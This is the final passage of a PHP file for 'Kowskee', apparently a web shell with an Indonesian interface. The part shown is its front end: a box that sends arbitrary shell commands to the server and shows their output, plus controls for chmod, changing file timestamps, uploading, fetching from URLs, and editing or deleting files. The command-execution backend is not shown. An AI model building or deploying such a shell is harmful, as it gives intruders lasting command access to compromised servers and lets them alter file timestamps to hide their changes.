        <textarea class="editor2" name="output" readonly placeholder="[hasil command akan muncul di sini]"><?php echo $hasil_command; ?></textarea>
        <input class="editor2" name="command" placeholder="ls -als" style="height:36px !important;color:#fff !important" value="<?php echo isset($_POST['command']) ? htmlspecialchars($_POST['command']) : ''; ?>">
        <div style="display:flex;gap:8px;margin-top:4px">
            <button class="btn primary" type="submit">command</button>
            <button type="button" class="btn" onclick="closeModal('command')">Batal</button>
        </div>
        </form>
    </div>
    </div>

    <div class="modal" id="chmodmodal" data-title="Ubah Permission"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>🔑 Ubah Permission</strong></span><button onclick="minimizeModal('chmodmodal')">—</button><button onclick="closeModal('chmodmodal')">✖</button></div>
        <form method="post"><input type="hidden" name="action" value="chmod">
        <input type="hidden" name="path" id="chmodpath">
        <input class="editor" style="height:auto" name="mode" id="chmodmode" placeholder="0644"><br><br>
        <button class="btn primary">Simpan</button> <button type="button" class="btn" onclick="closeModal('chmodmodal')">Batal</button>
        </form></div></div>

    <div class="modal" id="touchmodal" data-title="Ubah Timestamp"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>🕒 Ubah Timestamp</strong></span><button onclick="minimizeModal('touchmodal')">—</button><button onclick="closeModal('touchmodal')">✖</button></div>
        <form method="post"><input type="hidden" name="action" value="touch">
        <input type="hidden" name="path" id="touchpath">
        <p style="margin:8px 0 4px">Format: YYYY-MM-DD HH:MM:SS</p>
        <input class="editor" style="height:auto" name="mtime" id="touchmtime" placeholder="2026-09-16 15:29:00"><br><br>
        <button class="btn primary">Simpan</button> <button type="button" class="btn" onclick="closeModal('touchmodal')">Batal</button>
        </form></div></div>

    <div class="modal" id="aboutmodal" data-title="About"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>ℹ️ About Kowskee</strong></span><button onclick="minimizeModal('aboutmodal')">—</button><button onclick="closeModal('aboutmodal')">✖</button></div>
        <h3 style="margin:12px 0 4px;text-align:center">Kowskee</h3>
        <p style="color:#c8d0e8;margin:0 0 12px;text-align:center">JANGAN LUPA BERAK HARI INI</p>
        <img class="sysinfo-logo" src="https://i.ibb.co.com/JwS6cqFM/Kowskeev2.png" alt="logo" style="height:180px;display:block;margin:0 auto">
        <p style="color:#c8d0e8;font-size:12px;text-align:center;margin-top:12px">WHY? <code>WHEN?</code></p>
        <p style="margin-top:12px;border-top:1px solid var(--border);padding-top:10px;font-size:13px;text-align:center">Powered by <b>Kowskee</b> &copy; <?php echo date('Y'); ?></p>
    </div></div>

    <div class="modal" id="lightbox"><div class="modal-box" style="padding:0;background:none;border:none">
        <img class="lightbox-img" id="lightboximg" src="">
    </div></div>

    <div class="modal" id="codemodal" data-title="Editor"><div class="modal-box" style="width:97vw;max-width:1700px;height:94vh;padding:0;overflow:hidden;display:flex;flex-direction:column;background:rgba(10,14,39,0.98)">
        <div class="codebar">
            <strong id="codefilename">file</strong>
            <input type="text" id="codefilename_input" placeholder="nama file" style="display:none;width:220px">
            <select id="codelang">
                <option value="php">PHP</option>
                <option value="htmlmixed">HTML</option>
                <option value="css">CSS</option>
                <option value="javascript">JavaScript</option>
                <option value="xml">XML</option>
                <option value="markdown">Markdown</option>
                <option value="clike">C / C++ / Java</option>
                <option value="python">Python</option>
                <option value="sql">SQL</option>
                <option value="shell">Shell / Bash</option>
                <option value="text">Plain Text</option>
            </select>
            <span style="flex:1"></span>
            <button class="btn primary" id="codesave" style="display:none">💾 Simpan</button>
            <button class="btn" onclick="minimizeModal('codemodal')">—</button>
            <button class="btn" onclick="closeModal('codemodal')">✖ Tutup</button>
        </div>
        <textarea id="codeeditor"></textarea>
    </div></div>

    <form method="post" id="renameform" style="display:none">
        <input type="hidden" name="action" value="rename">
        <input type="hidden" name="old" id="renameold">
        <input type="hidden" name="new" id="renamenew">
    </form>
    <form method="post" id="copyform" style="display:none">
        <input type="hidden" name="action" id="copyaction" value="copy">
        <input type="hidden" name="path" id="copypath">
    </form>
    <form method="post" id="extractform" style="display:none">
        <input type="hidden" name="action" value="extract">
        <input type="hidden" name="path" id="extractpath">
    </form>
    <form method="post" id="delform" style="display:none">
        <input type="hidden" name="action" value="delete">
        <input type="hidden" name="path" id="delpath">
        <input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
    </form>
    <form method="post" id="compressform" style="display:none">
        <input type="hidden" name="action" value="compress">
        <input type="hidden" name="format" id="compressformat">
        <input type="hidden" name="items[]" id="compressitem">
    </form>

    <div class="ctxmenu" id="ctxmenu" style="display:none">
        <a href="#" onclick="ctxEdit();return false">✏️ Edit</a>
        <a href="#" onclick="ctxView();return false">👁️ View</a>
        <a href="#" onclick="ctxRename();return false">📝 Rename</a>
        <a href="#" onclick="ctxDelete();return false">🗑️ Delete</a>
        <a href="#" onclick="ctxDownload();return false">⬇️ Download</a>
        <a href="#" onclick="ctxCopy();return false">📄 Copy</a>
        <a href="#" onclick="ctxMove();return false">✂️ Move</a>
        <a href="#" onclick="ctxChmod();return false">🔑 Chmod</a>
        <a href="#" onclick="ctxTouch();return false">🕒 Ubah Waktu</a>
        <a href="#" id="ctx-extract" onclick="ctxExtract();return false">📤 Extract</a>
        <a href="#" onclick="ctxCompress();return false">🗜️ Compress</a>
        <a href="#" onclick="ctxInfo();return false">ℹ️ Info</a>
    </div>

    <div class="ctxmenu" id="bgmenu" style="display:none">
        <a href="#" onclick="openNewFile()">📄 Tambah File</a>
        <a href="#" onclick="openModal('mkdir')">📁 Tambah Folder</a>
        <a href="#" onclick="document.getElementById('fileinput').click()">⬆ Upload File</a>
        <a href="#" onclick="openModal('import')">🌐 Download URL</a>
        <a href="#" onclick="location.reload()">🔄 Refresh</a>
        <a href="#" onclick="openModal('aboutmodal')">ℹ️ Info</a>
    </div>

    <script>
    function $(id){return document.getElementById(id)}
    var loadingAbort = null;
    function showLoading(text){
        if (!$('loading')) return;
        $('loadingspin').style.display = 'block';
        $('loadingtext').textContent = text || 'Loading...';
        $('loadingtext').className = 'lt';
        $('loadingcancel').style.display = '';
        $('loadingcancel').textContent = 'Cancel';
        $('loadingcancel').onclick = cancelLoading;
        $('loading').style.display = 'flex';
        loadingAbort = null;
    }
    function showNavLoading(){
        if (!$('loading')) return;
        $('loadingspin').style.display = 'block';
        $('loadingtext').textContent = 'Memuat...';
        $('loadingtext').className = 'lt';
        $('loadingcancel').style.display = 'none';
        $('loading').style.display = 'flex';
    }
    function hideLoading(){ if ($('loading')) $('loading').style.display = 'none'; loadingAbort = null; }
    function loadingError(code){
        if (!$('loading')) return;
        $('loadingspin').style.display = 'none';
        var msg = code === 404 ? '404 — Not Found' : code === 403 ? '403 — Forbidden' : ('Error ' + code);
        $('loadingtext').textContent = msg;
        $('loadingtext').className = 'lt err';
        $('loadingcancel').textContent = 'Tutup';
        $('loadingcancel').onclick = hideLoading;
    }
    function cancelLoading(){ if (loadingAbort) loadingAbort.abort(); hideLoading(); }
    function openModal(id){ $(id).classList.add('open'); }
    function closeModal(id){ $(id).classList.remove('open'); }
    function minimizeModal(id){
        var m = $(id);
        m.classList.add('minimized');
        var chip = document.createElement('button');
        chip.className = 'minichip';
        chip.textContent = '⬆ ' + (m.getAttribute('data-title') || 'Popup');
        chip.onclick = function(){ m.classList.remove('minimized'); chip.remove(); };
        document.body.appendChild(chip);
    }
    function renameItem(path, name){
        var n = prompt('Nama baru:', name);
        if (n && n !== name) {
            $('renameold').value = path;
            $('renamenew').value = n;
            $('renameform').submit();
        }
    }
    function chmodItem(path, mode){
        $('chmodpath').value = path;
        $('chmodmode').value = mode;
        $('chmodmodal').classList.add('open');
    }
    function touchItem(path, mtime){
        $('touchpath').value = path;
        $('touchmtime').value = mtime;
        openModal('touchmodal');
    }
    function readFileCmd(form){
        var p = form.querySelector('input').value.trim();
        if (!p) return false;
        var name = p.split('/').pop() || p;
        openCode(p, name, false);
        return false;
    }
    var cmEditor = null;
    var codePath = null;
    function langFor(name){
        var ext = (name.split('.').pop() || '').toLowerCase();
        var map = {php:'php',html:'htmlmixed',htm:'htmlmixed',css:'css',js:'javascript',json:'javascript',xml:'xml',md:'markdown',c:'clike',h:'clike',cpp:'clike',java:'clike',py:'python',sql:'sql',sh:'shell',bash:'shell',txt:'text'};
        return map[ext] || 'text';
    }
    function initEditor(){
        if (!cmEditor) cmEditor = CodeMirror.fromTextArea($('codeeditor'), {lineNumbers:true, mode:'text', lineWrapping:true, theme:'material-darker'});
    }
    function openCode(path, name, editable){
        initEditor();
        codePath = path;
        $('codefilename').textContent = name;
        $('codefilename_input').style.display = 'none';
        var mode = langFor(name);
        $('codelang').value = mode;
        cmEditor.setOption('mode', mode);
        cmEditor.setOption('readOnly', !editable);
        $('codesave').style.display = editable ? '' : 'none';
        $('codemodal').classList.add('open');
        setTimeout(function(){ cmEditor.setSize('100%', Math.max(200, window.innerHeight * 0.94 - 54) + 'px'); cmEditor.refresh(); }, 50);
        showLoading('Memuat ' + name + '...');
        var ctrl = new AbortController();
        loadingAbort = ctrl;
        fetch('?raw=' + encodeURIComponent(path), {signal: ctrl.signal}).then(function(r){
            if (r.status === 200) return r.text();
            loadingError(r.status);
            throw {name: 'HTTPError', status: r.status};
        }).then(function(txt){
            hideLoading();
            cmEditor.setValue(txt);
            if (editable) cmEditor.focus();
            setTimeout(function(){ cmEditor.refresh(); }, 50);
        }).catch(function(err){
            if (err && err.name === 'AbortError') { hideLoading(); cmEditor.setValue(''); }
            else if (!(err && err.name === 'HTTPError')) { loadingError(0); }
        });
    }
    function openNewFile(){
        initEditor();
        codePath = null;
        $('codefilename').textContent = 'File baru';
        $('codefilename_input').style.display = '';
        $('codefilename_input').value = '';
        $('codelang').value = 'text';
        cmEditor.setOption('mode', 'text');
        cmEditor.setOption('readOnly', false);
        cmEditor.setValue('');
        $('codesave').style.display = '';
        $('codemodal').classList.add('open');
        setTimeout(function(){ cmEditor.setSize('100%', Math.max(200, window.innerHeight * 0.94 - 54) + 'px'); cmEditor.refresh(); cmEditor.focus(); }, 50);
    }
    $('codelang').addEventListener('change', function(){
        if (cmEditor) cmEditor.setOption('mode', this.value);
    });
    $('codesave').addEventListener('click', function(){
        if (!cmEditor) return;
        var fd = new FormData();
        if (codePath) {
            fd.append('action', 'save_edit');
            fd.append('path', codePath);
        } else {
            fd.append('action', 'create_file');
            fd.append('name', $('codefilename_input').value);
            fd.append('dir', parseHash().dir || '');
        }
        fd.append('content', cmEditor.getValue());
        showLoading('Menyimpan...');
        var ctrl = new AbortController();
        loadingAbort = ctrl;
        fetch(location.pathname, {method:'POST', body:fd, signal: ctrl.signal}).then(function(r){
            if (r.status === 200) { hideLoading(); location.reload(); }
            else loadingError(r.status);
        }).catch(function(err){
            if (err && err.name === 'AbortError') hideLoading();
        });
    });
    function copyItem(path, mode){
        $('copypath').value = path;
        $('copyaction').value = mode;
        $('copyform').submit();
    }
    function extractItem(path){
        $('extractpath').value = path;
        $('extractform').submit();
    }
    function delItem(path, name){
        if (confirm('Hapus "' + name + '"?')) {
            $('delpath').value = path;
            $('delform').submit();
        }
    }
    function batchDelete(){
        var boxes = document.querySelectorAll('input[name="items[]"]:checked');
        if (boxes.length === 0) { alert('Pilih item dulu.'); return; }
        if (confirm('Hapus ' + boxes.length + ' item?')) $('batchform').submit();
    }
    document.addEventListener('change', function(e){
        if (e.target && e.target.id === 'checkall') {
            document.querySelectorAll('input[name="items[]"]').forEach(function(c){ c.checked = e.target.checked; });
        }
    });
    document.addEventListener('click', function(e){
        var a = e.target.closest('.viewlink');
        if (!a) return;
        e.preventDefault();
        $('lightboximg').src = '?view=' + encodeURIComponent(a.getAttribute('data-full'));
        $('lightbox').classList.add('open');
    });
    $('lightbox').addEventListener('click', function(){this.classList.remove('open')});
    document.querySelectorAll('.modal').forEach(function(m){
        m.addEventListener('click', function(e){ if (e.target === m) m.classList.remove('open'); });
    });
    document.addEventListener('keydown', function(e){
        if (e.key === 'Delete') { e.preventDefault(); batchDelete(); }
        if (e.key === 'F2') {
            var first = document.querySelector('input[name="items[]"]:checked');
            if (first) { e.preventDefault(); renameItem(first.value, first.value.split('/').pop()); }
        }
    });
    var ctxPath = null, ctxName = null, ctxIsDir = false, ctxPerm = '';
    var CURDIR = <?php echo json_encode($cwd); ?>;
    function showCtx(path, name, isdir, perm, x, y){
        ctxPath = path; ctxName = name; ctxIsDir = isdir; ctxPerm = perm;
        var m = $('ctxmenu');
        var items = m.querySelectorAll('a');
        for (var i = 0; i < items.length; i++) items[i].style.display = '';
        document.getElementById('ctx-extract').style.display = (isdir || !/.(zip|tar|tar.gz|tar.bz2|gz|bz2)$/i.test(name)) ? 'none' : '';
        m.style.display = 'block';
        var w = m.offsetWidth, h = m.offsetHeight;
        m.style.left = Math.min(x, window.innerWidth - w - 8) + 'px';
        m.style.top = Math.min(y, window.innerHeight - h - 8) + 'px';
    }
    function showBg(x, y){
        var m = $('bgmenu');
        m.style.display = 'block';
        var w = m.offsetWidth, h = m.offsetHeight;
        m.style.left = Math.min(x, window.innerWidth - w - 8) + 'px';
        m.style.top = Math.min(y, window.innerHeight - h - 8) + 'px';
    }
    document.addEventListener('contextmenu', function(e){
        e.preventDefault();
        var tr = e.target.closest('tr[data-path]');
        if (tr) {
            showCtx(tr.getAttribute('data-path'), tr.getAttribute('data-name'), tr.getAttribute('data-isdir') === '1', tr.getAttribute('data-perm'), e.clientX, e.clientY);
        } else {
            showBg(e.clientX, e.clientY);
        }
    });
    function hideMenus(){ $('ctxmenu').style.display = 'none'; $('bgmenu').style.display = 'none'; }
    document.addEventListener('click', hideMenus);
    function ctxHide(){ hideMenus(); }
    function ctxEdit(){ ctxHide(); if (ctxPath && !ctxIsDir) openCode(ctxPath, ctxName, true); }
    function ctxView(){ ctxHide(); if (ctxPath && !ctxIsDir) openCode(ctxPath, ctxName, false); }
    function ctxRename(){ ctxHide(); if (ctxPath) renameItem(ctxPath, ctxName); }
    function ctxDelete(){ ctxHide(); if (ctxPath) delItem(ctxPath, ctxName); }
    function ctxDownload(){ ctxHide(); if (ctxPath && !ctxIsDir) location.href = '?dir=' + encodeURIComponent(CURDIR) + '&download=' + encodeURIComponent(ctxPath) + '&action=download'; }
    function ctxCopy(){ ctxHide(); if (ctxPath) copyItem(ctxPath, 'copy'); }
    function ctxMove(){ ctxHide(); if (ctxPath) copyItem(ctxPath, 'move'); }
    function ctxChmod(){ ctxHide(); if (ctxPath) chmodItem(ctxPath, ctxPerm); }
    function ctxTouch(){ ctxHide(); if (ctxPath) touchItem(ctxPath, ''); }
    function ctxExtract(){ ctxHide(); if (ctxPath) extractItem(ctxPath); }
    function ctxCompress(){
        ctxHide();
        if (!ctxPath) return;
        $('compressitem').value = ctxPath;
        $('compressformat').value = 'zip';
        $('compressform').submit();
    }
    function ctxInfo(){ ctxHide(); if (ctxPath) location.href = '?dir=' + encodeURIComponent(CURDIR) + '&info=' + encodeURIComponent(ctxPath); }
    document.addEventListener('click', function(e){
        var a = e.target.closest('a');
        if (!a) return;
        var href = a.getAttribute('href') || '';
        if (!href || href === '#' || href.indexOf('#') === 0) return;
        if (href.indexOf('action=download') !== -1) return;
        if (a.classList.contains('viewlink')) return;
        if (a.classList.contains('tx')) return;
        showNavLoading();
    });
    function parseHash(){
        var h = location.hash.replace(/^#/, '');
        var p = {};
        if (h) h.split('&').forEach(function(kv){
            var i = kv.indexOf('=');
            if (i >= 0) p[decodeURIComponent(kv.slice(0, i))] = decodeURIComponent(kv.slice(i + 1));
        });
        return p;
    }
    function loadContent(){
        var p = parseHash();
        var qs = [];
        for (var k in p) qs.push(encodeURIComponent(k) + '=' + encodeURIComponent(p[k]));
        if (p.dir) document.querySelectorAll('input.curdir').forEach(function(el){ el.value = p.dir; });
        showNavLoading();
        fetch(location.pathname + '?ajax=1' + (qs.length ? '&' + qs.join('&') : ''))
            .then(function(r){ return r.text(); })
            .then(function(html){ $('content').innerHTML = html; hideLoading(); })
            .catch(function(){ hideLoading(); });
    }
    function searchSubmit(f){
        var q = f.querySelector('input[name="q"]').value;
        var p = parseHash();
        var dir = p.dir || f.querySelector('input[name="dir"]').value || '';
        location.href = '?dir=' + encodeURIComponent(dir) + '&q=' + encodeURIComponent(q);
        return false;
    }
    function commandSubmit(f){
        var fd = new FormData(f);
        showLoading('Memproses...');
        fetch(location.pathname, { method: 'POST', body: fd })
            .then(function(r){ return r.text(); })
            .then(function(txt){
                hideLoading();
                f.querySelector('textarea[name="output"]').value = txt;
            })
            .catch(function(){ hideLoading(); });
        return false;
    }
    </script>

    <div class="loading" id="loading">
        <div class="loading-box">
            <div class="spinner" id="loadingspin"></div>
            <div class="lt" id="loadingtext">Loading...</div>
            <button class="btn" id="loadingcancel" onclick="cancelLoading()">Cancel</button>
        </div>
    </div>

    <footer class="footer">Powered by <b>Kowskee</b> &copy; <?php echo date('Y'); ?></footer>
    </body></html>
    <?php endif; ?>
